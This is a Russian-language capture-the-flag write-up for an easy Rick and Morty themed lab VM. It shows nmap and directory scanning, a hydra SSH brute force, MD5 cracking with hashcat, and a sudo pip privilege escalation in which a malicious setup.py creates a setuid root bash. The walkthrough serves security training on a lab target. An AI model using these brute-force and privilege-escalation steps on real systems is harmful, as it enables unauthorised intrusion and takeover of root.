Цель - найти все флаги(получить права доступа пользователя root)(сложность: Easy)

Решение:

1.Находим IP адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.17

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -v -p- 10.0.2.17 -oN H4shR1ckCTF
```
```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-31 00:52 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 00:52
  Completed NSE at 00:52, 0.00s elapsed
  Initiating NSE at 00:52
  Completed NSE at 00:52, 0.00s elapsed
  Initiating NSE at 00:52
  Completed NSE at 00:52, 0.00s elapsed
  Initiating ARP Ping Scan at 00:52
  Scanning 10.0.2.17 [1 port]
  Completed ARP Ping Scan at 00:52, 0.04s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 00:52
  Completed Parallel DNS resolution of 1 host. at 00:52, 2.01s elapsed
  Initiating SYN Stealth Scan at 00:52
  Scanning 10.0.2.17 [65535 ports]
  Discovered open port 22/tcp on 10.0.2.17
  Discovered open port 80/tcp on 10.0.2.17
  SYN Stealth Scan Timing: About 19.72% done; ETC: 00:54 (0:02:06 remaining)
  SYN Stealth Scan Timing: About 47.46% done; ETC: 00:54 (0:01:08 remaining)
  Completed SYN Stealth Scan at 00:54, 106.35s elapsed (65535 total ports)
  Initiating Service scan at 00:54
  Scanning 2 services on 10.0.2.17
  Completed Service scan at 00:54, 6.02s elapsed (2 services on 1 host)
  NSE: Script scanning 10.0.2.17.
  Initiating NSE at 00:54
  Completed NSE at 00:54, 5.03s elapsed
  Initiating NSE at 00:54
  Completed NSE at 00:54, 0.01s elapsed
  Initiating NSE at 00:54
  Completed NSE at 00:54, 0.00s elapsed
  Nmap scan report for 10.0.2.17
  Host is up (0.00067s latency).
  Not shown: 65532 filtered tcp ports (no-response)
  PORT   STATE  SERVICE VERSION
  21/tcp closed ftp
  22/tcp open   ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   2048 f3:39:98:36:df:e2:1a:87:f0:18:22:06:55:52:aa:f8 (RSA)
  |   256 fa:32:87:a1:78:a0:e1:67:12:ef:d8:d5:33:60:68:df (ECDSA)
  |_  256 1e:67:0f:0a:55:c1:86:69:5e:4d:cd:58:37:ba:de:ad (ED25519)
  80/tcp open   http    Apache httpd 2.4.29 ((Ubuntu))
  | http-robots.txt: 1 disallowed entry 
  |_/lookatme/
  | http-methods: 
  |_  Supported Methods: POST OPTIONS HEAD GET
  |_http-title: WEBSITE RICKKKK
  |_http-server-header: Apache/2.4.29 (Ubuntu)
  MAC Address: 08:00:27:AE:50:57 (Oracle VirtualBox virtual NIC)
  Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 00:54
  Completed NSE at 00:54, 0.00s elapsed
  Initiating NSE at 00:54
  Completed NSE at 00:54, 0.00s elapsed
  Initiating NSE at 00:54
  Completed NSE at 00:54, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 119.80 seconds
             Raw packets sent: 131151 (5.771MB) | Rcvd: 87 (3.476KB)
```

3.Перейдём и посмотрим что на 80м порту и конкретно на /robots.txt:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/38ba7b51-8054-4d12-89e7-d390d8be2e6b" />
и robots:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/4937c484-2d91-4208-a4fe-14897e468922" />
(Я этого не заметил, но это указана конкретная директория. А я просто сделал брутфорс директорий и также нашёл lookatme):
```bash
  feroxbuster -u http://10.0.2.17

```
```bash                                                                                                                                                               
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.17/
   🚩  In-Scope Url          │ 10.0.2.17
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  403      GET        9l       28w      274c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  404      GET        9l       31w      271c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  200      GET       54l       85w     2427c http://10.0.2.17/
  301      GET        9l       28w      309c http://10.0.2.17/lookatme => http://10.0.2.17/lookatme/
  [####################] - 55s    60002/60002   0s      found:2       errors:27784  
  [####################] - 55s    30000/30000   549/s   http://10.0.2.17/ 
  [####################] - 55s    30000/30000   549/s   http://10.0.2.17/lookatme/
```

4.Перейдя по http://10.0.2.17/lookatme видим:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/b8df1ece-b28b-49a6-8c85-8193c75331ce" />
а на странице разработчика:
<img width="1920" height="946" alt="image" src="https://github.com/user-attachments/assets/09623acc-4e49-4a69-ad74-48a1bb4f46be" />
По-видимому, это логин от чего-то, в нашем случае, скорее всего, от ssh. Проведём брутфорс атаку паролей на сервис ssh:
```bash
  hydra -l meeseeks -P /usr/share/wordlists/rockyou.txt ssh://10.0.2.17
```
```bash
  Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

  Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-07-31 00:59:47
  [WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
  [DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
  [DATA] attacking ssh://10.0.2.17:22/
  [22][ssh] host: 10.0.2.17   login: meeseeks   password: superman
  1 of 1 target successfully completed, 1 valid password found
  [WARNING] Writing restore file because 3 final worker threads did not complete until end.
  [ERROR] 3 targets did not resolve or could not be connected
  [ERROR] 0 target did not complete
  Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-07-31 00:59:57
```
login:password - meeseeks:superman

5.Заходим по ssh в систему под данным пользователем. Там видим базу данных с логинами и зашифрованными паролями:
```bash
  ssh meeseeks@10.0.2.17
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  meeseeks@10.0.2.17's password: 
  Welcome to Ubuntu 18.04 LTS (GNU/Linux 4.15.0-213-generic x86_64)
  
   * Documentation:  https://help.ubuntu.com
   * Management:     https://landscape.canonical.com
   * Support:        https://ubuntu.com/advantage
  
   System information disabled due to load higher than 1.0
  
  
  172 packages can be updated.
  82 updates are security updates.
  
  New release '20.04.6 LTS' available.
  Run 'do-release-upgrade' to upgrade to it.
  
  
  *** System restart required ***
  Last login: Tue Jul 21 14:20:30 2026 from 10.0.2.15
  meeseeks@ctf:~$ id
  uid=1002(meeseeks) gid=1006(meeseeks) groups=1006(meeseeks)
  meeseeks@ctf:/home$ ls -la meeseeks/
  total 48
  drwxr-xr-x 4 meeseeks meeseeks  4096 Jul 21 14:29 .
  drwxr-xr-x 6 root     root      4096 Jul 26  2024 ..
  -rw------- 1 meeseeks meeseeks   505 Jul 21 14:34 .bash_history
  -rw-r--r-- 1 meeseeks meeseeks   220 Jul 26  2024 .bash_logout
  -rw-r--r-- 1 meeseeks meeseeks  3771 Jul 26  2024 .bashrc
  drwx------ 2 meeseeks meeseeks  4096 Jul 26  2024 .cache
  -rw-r--r-- 1 meeseeks meeseeks 12288 Jul 26  2024 challenge.db
  drwx------ 3 meeseeks meeseeks  4096 Jul 26  2024 .gnupg
  -rw-r--r-- 1 meeseeks meeseeks   807 Jul 26  2024 .profile
  -rw------- 1 meeseeks meeseeks   536 Jul 21 14:29 .sqlite_history
  meeseeks@ctf:/home$ cd meeseeks/
  meeseeks@ctf:~$ cat challenge.db 
  �__�l�7tableusersusersCREATE TABLE users (
      username TEXT PRIMARY KEY,
      password_hash TEXT NOT NULL
  ����)Msummerdaeccf0ad3c1fc8c8015205c332f5b42(Mmorty8621ffdbc5698829397d97767ac13db3'Mrick2aee1c40199c7754da766e61452612cc
  ����
  summer  morty   rick
```
Имеем:
```bash
  logins:
    summer
    morty
    rick
```
```bash
  Passwords:
    daeccf0ad3c1fc8c8015205c332f5b42
    8621ffdbc5698829397d97767ac13db3
    2aee1c40199c7754da766e61452612cc
```

6.Любым способом определяем, какой тип шифрования у данных паролей (спец утилиты, интернет, ии, итд) -> MD5. Теперь пробуем декодировать эти пароли с помощью hashcat:
```bash
  hashcat -m 0 -a 0 H4shR1ckCTF_pas /usr/share/wordlists/rockyou.txt --force > cracked.txt
  cat cracked.txt
```
```bash
  hashcat (v7.1.2) starting
  
  You have enabled --force to bypass dangerous warnings and errors!
  This can hide serious problems and should only be done when debugging.
  Do not report hashcat issues encountered when using --force.
  
  Initializing bridges. Please be patient...Initialized bridgesInitializing backend runtimes. Please be patient...Initialized backend runtimesInitializing backend devices. Please be patient...Initialized backend devicesOpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
  ====================================================================================================================================================
  * Device #01: cpu-penryn-12th Gen Intel(R) Core(TM) i5-12450H, 1468/2937 MB (512 MB allocatable), 4MCU
  
  Minimum password length supported by kernel: 0
  Maximum password length supported by kernel: 256
  
  Counting lines in H4shR1ckCTF_pas. Please be patient...Counted lines in H4shR1ckCTF_pasParsing Hashes: 1/3 (33.33%)...Parsed Hashes: 3/3 (100.00%)Sorting hashes. Please be patient...Sorted hashesRemoving duplicate hashes. Please be patient...Removed duplicate hashesSorting salts. Please be patient...Sorted saltsComparing hashes with potfile entries. Please be patient...Compared hashes with potfile entriesGenerating bitmap tables...Generated bitmap tablesHashes: 3 digests; 3 unique digests, 1 unique salts
  Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
  Rules: 1
  
  Optimizers applied:
  * Zero-Byte
  * Early-Skip
  * Not-Salted
  * Not-Iterated
  * Single-Salt
  * Raw-Hash
  
  ATTENTION! Pure (unoptimized) backend kernels selected.
  Pure kernels can crack longer passwords, but drastically reduce performance.
  If you want to switch to optimized kernels, append -O to your commandline.
  See the above message to find out about the exact limits.
  
  Watchdog: Temperature abort trigger set to 90c
  
  Initializing bridge salts. Please be patient...Initialized bridge saltsInitializing device kernels and memory. Please be patient...Initializing backend runtime for device #1. Please be patient...Initialized backend runtime for device #1Host memory allocated for this attack: 513 MB (1619 MB free)
  
  Initialized device kernels and memoryStarting self-test. Please be patient...Finished self-testDictionary cache building /usr/share/wordlists/rockyou.txt: 33553434 bytes (23.98%)Dictionary cache building /usr/share/wordlists/rockyou.txt: 67106869 bytes (47.96%)Dictionary cache built:
  * Filename..: /usr/share/wordlists/rockyou.txt
  * Passwords.: 14344392
  * Bytes.....: 139921507
  * Keyspace..: 14344385
  * Runtime...: 1 sec
  
  8621ffdbc5698829397d97767ac13db3:dragon                   
  2aee1c40199c7754da766e61452612cc:fuckoff                  
  daeccf0ad3c1fc8c8015205c332f5b42:apples                   
                                                            
  Session..........: hashcat
  Status...........: Cracked
  Hash.Mode........: 0 (MD5)
  Hash.Target......: H4shR1ckCTF_pas
  Time.Started.....: Fri Jul 31 01:24:39 2026, (0 secs)
  Time.Estimated...: Fri Jul 31 01:24:39 2026, (0 secs)
  Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
  Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
  Guess.Queue......: 1/1 (100.00%)
  Speed.#01........:    26112 H/s (1.05ms) @ Accel:1024 Loops:1 Thr:1 Vec:4
  Recovered........: 3/3 (100.00%) Digests (total), 3/3 (100.00%) Digests (new)
  Progress.........: 4096/14344385 (0.03%)
  Rejected.........: 0/4096 (0.00%)
  Restore.Point....: 0/14344385 (0.00%)
  Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
  Candidate.Engine.: Device Generator
  Candidates.#01...: 123456 -> oooooo
  Hardware.Mon.#01.: Util: 47%
```

7.В итоге мы получили логины и пароли к ним для подключения каждого этого пользователя к системе по ssh:
```bash
  summer:apples
  morty:dragon
  rick:fuckoff
```
(Далее я буду подключаться пользователями в такой последовательности, в какой они идут по важности привелегий в этом CTF(так как уже прошёл это задание и поэтому так будет комфортнее выглядеть мой write-up))

8.Подлкючаемся к summer:
```bash
  ssh summer@10.0.2.17            
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  summer@10.0.2.17's password:
```
```bash
  Welcome to Ubuntu 18.04 LTS (GNU/Linux 4.15.0-213-generic x86_64)

   * Documentation:  https://help.ubuntu.com
   * Management:     https://landscape.canonical.com
   * Support:        https://ubuntu.com/advantage
  
    System information as of Fri Jul 31 05:27:21 UTC 2026
  
    System load:  0.0                Processes:             104
    Usage of /:   19.7% of 24.44GB   Users logged in:       2
    Memory usage: 23%                IP address for enp0s3: 10.0.2.17
    Swap usage:   0%
  
  
  132 packages can be updated.
  42 updates are security updates.
  
  New release '20.04.6 LTS' available.
  Run 'do-release-upgrade' to upgrade to it.
  
  
  *** System restart required ***
  Last login: Tue Jul 21 14:37:51 2026 from 10.0.2.15
  summer@ctf:~$ ls
  flag.txt
  summer@ctf:~$ cat flag.txt 
  CTF{Im_going_to_do_it_flag}
```
Нашли 1й флаг

9.Подключаемся к rick:
```bash
  ssh rick@10.0.2.17              
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  rick@10.0.2.17's password:
```
```bash
  Welcome to Ubuntu 18.04 LTS (GNU/Linux 4.15.0-213-generic x86_64)

   * Documentation:  https://help.ubuntu.com
   * Management:     https://landscape.canonical.com
   * Support:        https://ubuntu.com/advantage
  
    System information as of Fri Jul 31 05:28:01 UTC 2026
  
    System load:  0.0                Processes:             109
    Usage of /:   19.7% of 24.44GB   Users logged in:       3
    Memory usage: 23%                IP address for enp0s3: 10.0.2.17
    Swap usage:   0%
  
  
  132 packages can be updated.
  42 updates are security updates.
  
  New release '20.04.6 LTS' available.
  Run 'do-release-upgrade' to upgrade to it.
  
  
  *** System restart required ***
  Last login: Tue Jul 21 14:36:32 2026 from 10.0.2.15
  rick@ctf:~$ ls
  flag.txt
  rick@ctf:~$ cat flag.txt
  CTF{Get_Schwifty}
```
нашли 2й флаг

10.Подключаемся к morty:
```bash
  ssh morty@10.0.2.17             
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  morty@10.0.2.17's password:
```
```bash
  Welcome to Ubuntu 18.04 LTS (GNU/Linux 4.15.0-213-generic x86_64)
  
   * Documentation:  https://help.ubuntu.com
   * Management:     https://landscape.canonical.com
   * Support:        https://ubuntu.com/advantage
  
    System information as of Fri Jul 31 05:26:10 UTC 2026
  
    System load:  0.0                Processes:             99
    Usage of /:   19.7% of 24.44GB   Users logged in:       1
    Memory usage: 22%                IP address for enp0s3: 10.0.2.17
    Swap usage:   0%
  
  
  132 packages can be updated.
  42 updates are security updates.
  
  New release '20.04.6 LTS' available.
  Run 'do-release-upgrade' to upgrade to it.
  
  
  *** System restart required ***
  Last login: Tue Jul 21 14:38:20 2026 from 10.0.2.15
  morty@ctf:~$ ls
  flag.txt  letter.txt
  morty@ctf:~$ cat flag.txt 
  CTF{Oh_jeez_Rick}
  morty@ctf:~$ cat letter.txt 
  
  Morrrtty, I’m giving you pip permission for our next adventure.
  Don’t f*ck it up like you did with the teleportation gun formula!
  
          - Rick
```
нашли 3й флаг

11.Из всех 4х пользователей только у morty я увидел более свободные права, чем у остальных:
```bash
  morty@ctf:~$ id
  uid=1003(morty) gid=1007(morty) groups=1007(morty)
  morty@ctf:~$ sudo -l
  Matching Defaults entries for morty on ctf:
      env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User morty may run the following commands on ctf:
      (ALL) NOPASSWD: /usr/bin/pip
```

12.Ищем векторы для повышения привилегий(в моём случае совмещая ии и GTFObins). Найдена вот такой набор команд для повышения привbлегий:
```bash
  TF=$(mktemp -d)
  
  cat > $TF/setup.py << 'EOF'
  > from setuptools import setup
  > from setuptools.command.install import install
  > import os
  > 
  > class Exploit(install):
  >     def run(self):
  >         os.system("cp /bin/bash /tmp/root_bash && chmod 4755 /tmp/root_bash")
  >         install.run(self)
  > 
  > setup(name='exploit', version='1.0', cmdclass={'install': Exploit})
  > EOF
  
  sudo -H pip install --no-cache-dir $TF
  
  /tmp/root_bash -p
```
Производим такой порядок команд на нашей жертве:
```bash
  morty@ctf:~$ TF=$(mktemp -d)
  morty@ctf:~$ cat > $TF/setup.py << 'EOF'
  > from setuptools import setup
  > from setuptools.command.install import install
  > import os
  > 
  > class Exploit(install):
  >     def run(self):
  >         os.system("cp /bin/bash /tmp/root_bash && chmod 4755 /tmp/root_bash")
  >         install.run(self)
  > 
  > setup(name='exploit', version='1.0', cmdclass={'install': Exploit})
  > EOF
  morty@ctf:~$ sudo -H pip install --no-cache-dir $TF
  Processing /tmp/tmp.sHrZ1CSCT7
  Installing collected packages: exploit
    Running setup.py install for exploit ... done
  Successfully installed exploit-1.0
  morty@ctf:~$ /tmp/root_bash -p
  root_bash-4.4# sudo -l
  Matching Defaults entries for morty on ctf:
      env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User morty may run the following commands on ctf:
      (ALL) NOPASSWD: /usr/bin/pip
  root_bash-4.4# id
  uid=1003(morty) gid=1007(morty) euid=0(root) groups=1007(morty)
```
Как будто бы мало чего поменялось, НО заметим, что euid=0(root) => мы уже root, но по effective UID (euid=0) (можно конечно получить полноценный root shell(uid=0), но я попробовал пройти в директорию root и у меня и без этого всё вышло, но на всякий случай - получение полноценного root shell: ```bash   python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'```):
```bash
  root_bash-4.4# cd /root
  root_bash-4.4# ls
  root.txt
  root_bash-4.4# cat root.txt 
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢿⢦⣀⠀⠀⠀⠀⠀⠀⠀⠀⣴⡆⠀⠀⠀⠀⠀⠀⠀
   ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⡄⠙⠳⣄⠀⠀⠀⠀⠀⡼⠋⢹⠀⠀⠀⠀⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣧⠀⠀⠈⠳⣄⠀⣠⠞⠁⠀⢸⠀⠀⠀⠀⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⠀⠀⠀⠀⠈⠛⠁⠀⠀⠀⣾⠀⠀⠀⣀⣀⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢴⠤⠤⣀⣠⠤⠤⠇⠀⠀⢀⣠⣤⣤⣤⣀⣀⡀⠙⠊⠉⠉⣹⠃⠀⠀
  ⠀⠀⢀⡖⠚⠙⠒⢤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢳⡀⠀⠀⠀⠀⠀⣠⣾⠿⢚⡭⠤⠶⠦⠤⣉⣧⡀⠀⣰⠃⠀⠀⠀
  ⠀⠀⠘⣇⠀⠀⠐⢄⡈⠓⢤⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠹⣄⠀⠀⠀⣼⡟⣡⠞⠉⠀⠀⠀⠀⣀⠀⠹⡀⢰⣇⠀⠀⠀⠀
  ⠀⠀⠀⠘⣆⠀⠀⠀⠙⢦⡀⠙⠲⣄⠀⠀⠀⠀⠀⠀⠀⢀⣸⠆⠀⢰⠙⢋⠤⠤⠴⣶⠄⠀⣋⠤⠤⢤⣇⠀⠈⠓⣲⡦⠀
  ⠀⠀⠀⠀⠘⢦⠀⠀⠀⠀⠙⢦⡀⠀⠙⠦⡀⠶⣞⡋⠉⠉⠀⠀⠀⢸⡴⠁⠀⠀⠀⠀⢣⡼⠁⠀⠀⠀⠘⡄⢠⠞⠁⠀⠀
  ⠀⠀⠀⠀⠀⠈⢧⡀⢠⡶⢋⣭⠿⠦⠤⢤⣈⡓⢄⡙⠲⢄⣀⠀⠀⢸⢧⠀⠀⠀⠈⠀⣸⢳⡀⠀⠀⠀⣠⠇⠻⡀⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⠳⣿⢿⡟⠀⡀⠀⠀⠀⢢⠙⢦⠙⠢⣤⠞⠀⠀⢸⡀⢑⡢⠤⢤⠞⠁⠰⠉⣒⢒⡊⢹⡀⠀⣩⡷⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⢻⠀⣤⡀⠀⡆⠈⣷⣌⣳⣞⣁⡀⠀⢀⢾⡇⠀⠉⠉⠁⠀⠰⣀⠇⠀⠉⠀⢸⢹⡏⠁⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⠼⡇⢻⣟⣒⡷⡤⠏⠙⣟⣧⠀⠉⣹⠾⡀⣷⠀⠀⠀⠀⠀⢀⣠⣴⣶⣶⣯⣿⣿⡽⠦⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⢠⡞⠁⠀⣧⢸⣠⠼⠞⠛⠲⢦⣼⣸⡓⣤⠿⠤⢼⣿⣦⣀⣤⣶⣿⣿⣿⡿⠛⠛⣿⡿⠟⠃⠀⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⢠⡟⠀⠀⣤⣿⣼⣷⣤⡀⠀⠀⣾⣟⣻⣿⣿⠳⡀⠀⢿⣿⣿⣿⡿⣿⣷⠚⠁⠀⠀⣸⠓⢤⠀⠀⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⡞⠀⠀⡾⢿⣿⠟⠚⠛⢾⡆⠀⡟⠉⠀⠈⠙⣧⠈⠢⡀⠛⠛⡿⣅⣰⣿⣀⣠⡤⡞⠁⠀⠀⠱⡄⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⣇⠀⢰⠃⢸⡇⠀⠀⠀⠀⢳⠀⢇⠀⠀⠀⢀⡿⡆⠀⢹⣀⡜⠀⢸⠀⠉⠁⢹⠀⠘⣄⠀⠀⠀⢸⡀⠀⠀
  ⠀⠀⠀⠀⠀⠀⠸⡄⢸⡄⠈⢧⣀⠀⠀⣠⣞⠀⠨⠷⣶⣖⣿⣗⣷⠀⠀⡿⣄⠀⢸⠀⠀⠀⠘⡇⠀⣼⡀⠀⠀⣸⠃⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⠘⣾⠇⠀⠹⣿⣭⣉⣽⡟⠈⠉⡠⢽⡿⡯⢿⡿⠀⠀⡇⠈⡦⢸⠀⠀⠀⠀⡇⢸⠟⠀⠀⢠⠏⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⠀⠸⣄⣀⠀⠈⠉⢻⡝⣄⠀⠚⠋⠀⠃⢱⢸⠀⠀⠀⣷⡜⠁⢸⡄⠀⠀⠀⣽⠋⠀⠀⣰⠛⡀⠀⠀⠀
  ⠀⠀⠀⠀⠀⠀⠀⢀⡴⠋⠉⠣⣀⠀⠀⠻⣞⢦⣠⢤⡔⢶⣻⢸⠀⠀⠀⢸⣧⠀⠘⡇⠀⢀⡼⠁⠀⢀⣼⠁⠀⢣⠀⠀⠀
  ⠀⠀⠀⠀⠀⣠⠖⠁⠀⠀⠀⠀⠈⠙⠒⠒⠻⣯⡿⠀⠀⠀⠁⢸⣄⡀⠀⠀⣏⢣⠀⢧⢠⠞⠀⠀⣠⠏⡏⠀⠀⠘⡀⠀⠀
  ⠀⠀⠀⢀⠔⠁⠀⠀⠀⣠⠎⠀⠀⠀⠀⠀⠀⢹⠄⠀⠀⠀⠀⢈⣸⠇⠀⠀⠸⡀⠳⣸⠋⠀⠀⡴⢻⠀⡇⠀⠀⠀⢣⠀⠀
  ⠀⠀⠔⠙⢦⡀⠀⡠⠚⡟⠀⠀⠀⠀⠀⠀⠀⠘⠦⣤⡀⢀⣶⠋⠁⠀⠀⠀⠀⢳⡜⠁⠀⢀⠞⠁⠈⣇⠇⠀⠀⠀⠈⣇⠀
  ⠄⠀⠀⠀⠠⠟⠋⠁⠜⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠇⠿⠋⠙⠧⠀⠀⠀⠀⠰⠟⠀⠀⠰⠋⠀⠀⠀⠿⠆⠀⠀⠀⠀⠸⠄
  
  
               CTF{Wubba_Lubba_Dub_Dub}
```
Вот мы и нашли наш последний флаг)
